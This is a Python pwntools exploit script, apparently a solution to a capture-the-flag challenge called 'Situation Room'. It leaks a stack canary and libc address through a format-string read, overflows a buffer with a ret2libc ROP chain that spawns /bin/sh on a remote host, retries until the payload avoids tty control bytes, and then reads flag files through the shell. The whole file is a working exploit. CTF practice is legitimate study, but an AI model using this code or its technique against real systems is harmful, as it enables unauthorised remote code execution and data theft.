#!/usr/bin/env python3
"""Situation Room: retry until the randomized payload contains no tty control bytes.

The remote appears to attach a canonical-mode pty. Control characters in the
canary / libc addresses get interpreted by the line discipline and corrupt the
payload. ASLR re-randomizes on every connection, so retry until clean.
"""
import re
import time

from pwn import context, ELF, ROP, remote, p64

context.log_level = "error"
context.arch = "amd64"
HOST, PORT = "bore.pub", 40021
l = ELF("/tmp/libc.so.6", checksec=False)
SYSTEM = l.symbols["system"]
BINSH = next(l.search(b"/bin/sh\x00"))
POPRDI = ROP(l).find_gadget(["pop rdi", "ret"]).address
RET = ROP(l).find_gadget(["ret"]).address
SCM = 0x2a1ca

BAD = {0x03, 0x04, 0x05, 0x08, 0x0A, 0x0D, 0x0F, 0x11, 0x12,
       0x13, 0x15, 0x16, 0x17, 0x1A, 0x1C, 0x7F}

for attempt in range(1, 41):
    try:
        p = remote(HOST, PORT)
        p.recvuntil(b"Officer ID: ")
        p.send(b"|%23$p|%24$p|%25$p|" + b"\x00\n")
        p.recvuntil(b"Access log entry for: ")
        line = p.recvuntil(b"Authority:")
        parts = line.split(b"|")
        canary, _rbp, retaddr = [int(x, 16) for x in parts[1:4]]
        libc = retaddr - SCM
        payload = b"A" * 0x48 + p64(canary) + p64(0)
        payload += p64(libc + RET) + p64(libc + POPRDI) + p64(libc + BINSH) + p64(libc + SYSTEM)

        dirty = sorted({b for b in payload if b in BAD})
        if dirty:
            print(f"[{attempt:>2}] skip, control bytes {[hex(x) for x in dirty]}")
            p.close()
            continue

        print(f"[{attempt:>2}] clean payload, libc={libc:#x}")
        p.recvuntil(b"Transmit orders: ")
        p.send(payload)
        time.sleep(0.15)
        p.send(b"\n")
        time.sleep(0.7)
        p.sendline(b"echo MARK; id; cat /flag* flag* /home/*/flag* /app/flag* 2>/dev/null")
        time.sleep(1.2)
        try:
            out = p.recvall(timeout=6)
        except Exception:
            out = b""
        text = out.decode("utf-8", "replace")
        print("   ->", text.replace("\n", " | ")[:300])
        m = re.search(rb"zensectf\{[^}]*\}", out)
        if m:
            print("FLAG:", m.group(0).decode())
            break
        p.close()
    except Exception as e:
        print(f"[{attempt:>2}] error {e}")
else:
    print("no flag after retries")
